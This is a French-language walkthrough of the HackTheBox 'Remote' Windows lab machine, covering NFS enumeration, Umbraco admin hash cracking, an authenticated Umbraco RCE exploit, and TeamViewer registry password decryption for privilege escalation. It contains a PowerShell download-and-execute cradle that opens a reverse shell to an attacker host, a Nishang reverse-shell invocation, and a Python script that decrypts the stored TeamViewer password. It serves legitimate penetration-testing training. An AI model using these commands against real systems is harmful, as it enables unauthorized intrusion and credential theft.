---
description: >-
  Remote HackTheBox Easy Windows machine writeup covering SMB enumeration and privilege escalation, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Remote HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/234" %}

{% hint style="warning" %}
**Skills**:

* Web Enumeration
* NFS Enumeration - Showmount
* Information Leakage
* Abusing Umbraco Admin Panel
* Umbraco CMS - Remote Code Execution by authenticated administrators
* Obtaining the TeamViewer password from the system registers (AES128 - CBC) \[Privilege Escalation]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (1262).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1263).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**\
Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap :

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.180 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1264).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractport :**\
Utilisation de la fonction extractport pour afficher de manière synthétique les ports ouverts et les copier dans le presse-papiers.

<figure><img src="../../../.gitbook/assets/image (1265).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap :**\
Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p21,80,111,135,139,445,2049,5985,47001,49664,49665,49666,49667,49678,49679,49680 10.10.10.180 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1266).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1267).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/image (1269).png" alt="" width="563"><figcaption></figcaption></figure>

### Web (port 80):

```bash
whatweb http://remote.htb
```

<div align="center" data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1274).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../../.gitbook/assets/image (1270).png" alt=""><figcaption></figcaption></figure>

### SMB - port 445

Énumération **SMB :**

```bash
crackmapexec smb 10.10.10.180
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1271).png" alt=""><figcaption></figcaption></figure></div>

### **SMB Client (null session) :**

```bash
smbclient -L 10.10.10.180 -N
```

<figure><img src="../../../.gitbook/assets/image (1272).png" alt=""><figcaption></figcaption></figure>

### FTP (21) anonymous

Nous avons la capacité de nous connecter par FTP avec l'utilisateur anonyme, mais nous ne pouvons ni lister des fichiers ni en ajouter.

```bash
ftp 10.10.10.180

put test.txt
```

<figure><img src="../../../.gitbook/assets/image (1273).png" alt=""><figcaption></figcaption></figure>

## NFS Service (port 2049)

{% hint style="info" %}
Le Network File System (NFS) est un protocole de niveau application selon le modèle OSI. Il est utilisé pour créer des systèmes de fichiers distribués dans un réseau local, permettant ainsi à différents systèmes connectés d'accéder à des fichiers distants comme s'ils étaient locaux.
{% endhint %}

Pour lister les fichiers avec `mount` :

```bash
showmount -e 10.10.10.180
```

On observe un `/site_backups` qui peut être vu par tout le monde.

<figure><img src="../../../.gitbook/assets/image (1275).png" alt="" width="563"><figcaption></figcaption></figure>

Pour importer ce fichier, il faut créer un répertoire et monter sur notre machine comme suit :

```bash
mkdir /mnt/mounted_files

mount -t nfs 10.10.10.180:/site_backups /mnt/mounted_files
```

<figure><img src="../../../.gitbook/assets/image (1276).png" alt=""><figcaption></figcaption></figure>

Avec `tree`, nous allons lister tous les dossiers de la monture pour avoir une idée :

```
tree -L 2
```

Nous voyons un dossier `.config` de configuration et `sdf` de la base de données Umbraco (un CMS) du port 80.

<figure><img src="../../../.gitbook/assets/image (1278).png" alt=""><figcaption></figcaption></figure>

Le fichier `.conf` ne contient rien d'intéressant, et le `umbraco.sdf` est un fichier binaire.

<figure><img src="../../../.gitbook/assets/image (1279).png" alt=""><figcaption></figcaption></figure>

Nous allons utiliser `strings` pour afficher les caractères visibles et les mettre dans notre répertoire pour une analyse détaillée :

```bash
strings Umbraco.sdf > /home/jordan/Desktop/htb/remote/content/output
```

Nous trouvons des mots de passe "admin" et un utilisateur "smith".

<figure><img src="../../../.gitbook/assets/image (1281).png" alt=""><figcaption></figcaption></figure>

### Crackage mots de passe:

Admin (hash): `b8be16afba8c314ad33d812f22a04991b90e2aaa`

{% embed url="https://crackstation.net/" %}

<figure><img src="../../../.gitbook/assets/image (1282).png" alt=""><figcaption></figcaption></figure>

Admin: `baconandcheese`

#### Avec crackmapexec comme le service smb est exposer on va esseyer de s'authentifier et valider

```bash
crackmapexec smb 10.10.10.180 -u 'smith' -p 'baconandcheese'
crackmapexec smb 10.10.10.180 -u 'administrator' -p 'baconandcheese'
```

#### aucun effet

<figure><img src="../../../.gitbook/assets/{9A568C00-E4DD-4EBF-B476-5DF9D0C1C44A}.png" alt=""><figcaption></figcaption></figure>

## Vulnerability RCE (Umbraco CMS)

Nous trouvons un panel d'administration et allons essayer l'authentification de l'utilisateur admin :

`admin@htb.local:baconandcheese`

<figure><img src="../../../.gitbook/assets/{382433B0-312E-419C-A5C0-176F5F8BF31F}.png" alt=""><figcaption></figcaption></figure>

Nous avons accès.

<figure><img src="../../../.gitbook/assets/image (1283).png" alt=""><figcaption></figcaption></figure>

Nous allons chercher sur `Searchsploit` les vulnérabilités de ce CMS et trouvons un script RCE pour Umbraco.

<figure><img src="../../../.gitbook/assets/image (1284).png" alt=""><figcaption></figcaption></figure>

`searchsploit -m aspx/webapps/46153.py`

Nous allons modifier les paramètres de login, de mot de passe et d'hôte dans le script.

<figure><img src="../../../.gitbook/assets/image (1288).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la connectivité avec un ping :**\
Nous allons exécuter cette commande pour le serveur, et nous nous mettrons en écoute avec tcpdump

```bash
/c ping 10.10.14.6

tcpdump -i tun0 icmp
```

<figure><img src="../../../.gitbook/assets/image (1290).png" alt=""><figcaption></figcaption></figure>

Une fois que nous voyons que nous pouvons exécuter des commandes, nous allons télécharger dans notre équipe le script `PS.ps1`.

{% embed url="https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Shells/Invoke-PowerShellTcp.ps1" %}

À la fin du script, nous ajoutons la ligne suivante :

```bash
Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.6 -Port 4444
```

<figure><img src="../../../.gitbook/assets/image (1291).png" alt="" width="563"><figcaption></figcaption></figure>

Nous allons créer un serveur web avec le script `PS.ps1` :

```bash
python3 -m http.server 80
```

Ensuite, nous allons modifier la commande pour pointer vers notre serveur web :

{% code fullWidth="true" %}
```
/c powershell IEX(New-Object Net.WebClient).downloadString(\'http://10.10.14.6/PS.ps1\')
```
{% endcode %}

Finalement, nous nous mettons en écoute sur le port 4444 :

```bash
rlwrap nc -nlvp 4444
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1292).png" alt=""><figcaption></figcaption></figure></div>

Accès au fichier `user.txt` et constatation que TeamViewer est installé

<figure><img src="../../../.gitbook/assets/image (1293).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation:

Si l’on observe les tâches en cours d’exécution, on peut voir TeamViewer version 7.

```powershell
tasklist /svc
```

<figure><img src="../../../.gitbook/assets/image (1255).png" alt=""><figcaption></figcaption></figure>

En cherchant dans les scripts de Metasploit, on en trouve un qui permet de récupérer le mot de passe de TeamViewer :

```powershell
locate teamviewer | grep metasploit
```

<figure><img src="../../../.gitbook/assets/image (1256).png" alt=""><figcaption></figcaption></figure>

En analysant le script, il faut tout d'abord obtenir la clé (en fonction de la version) depuis le registre :

`HKLM\SOFTWARE\WOW6432Node\TeamViewer\Version7', 'Version`

Ensuite, on doit examiner les propriétés de sécurité, en particulier le mot de passe AES :

```powershell
cd HKLM:SOFTWARE\WOW6432Node\TeamViewer\\Version7

(Get-ItemProperty .).SecurityPasswordAES
```

<figure><img src="../../../.gitbook/assets/image (1257).png" alt=""><figcaption></figcaption></figure>

On va mettre dans `ciphertext` les octets suivants :

`255,155,28,115,214,107,206,49,172,65,62,174,19,27,70,79,88,47,108,226,209,225,243,218,126,141,55,107,38,57,78,91`

### Script Python Automatisation:

Voici le script qui automatise tout cela :

```python
from itertools import product
from Crypto.Cipher import AES 
import Crypto.Cipher.AES

IV = b"\x01\x00\x01\x00\x67\x24\x4F\x43\x6E\x67\x62\xF2\x5E\xA8\xD7\x04"
key = b"\x06\x02\x00\x00\x00\xa4\x00\x00\x52\x53\x41\x31\x00\x04\x00\x00"


decipher = AES.new(key,AES.MODE_CBC,IV)
ciphertext = bytes([255,155,28,115,214,107,206,49,172,65,62,174,19,27,70,79,88,47,108,226,209,225,243,218,126,141,55,107,38,57,78,91])


plaintext = decipher.decrypt(ciphertext).decode()
print(plaintext)
```

<figure><img src="../../../.gitbook/assets/image (1258).png" alt=""><figcaption></figcaption></figure>

Le mot de passe est `!R3m0te!`.

On va vérifier avec CrackMapExec si le mot de passe est correct pour l'utilisateur `Administrator` :

```bash
crackmapexec smb 10.10.10.180 -u 'Administrator' -p '!R3m0te!'
```

<figure><img src="../../../.gitbook/assets/image (1259).png" alt=""><figcaption></figcaption></figure>

On se connecte avec Evil-WinRM, car le service d'administration de Windows à distance est actif sur le port 5985 :

<pre class="language-bash"><code class="lang-bash"><strong>evil-winrm -i 10.10.10.180 -u 'Administrator' -p '!R3m0te!'
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/image (1260).png" alt=""><figcaption></figcaption></figure>

### Flag root Final :)

<figure><img src="../../../.gitbook/assets/image (1261).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{39DC4A55-52D4-4DB7-B206-C48C813FBAE9}.png" alt="" width="529"><figcaption></figcaption></figure>
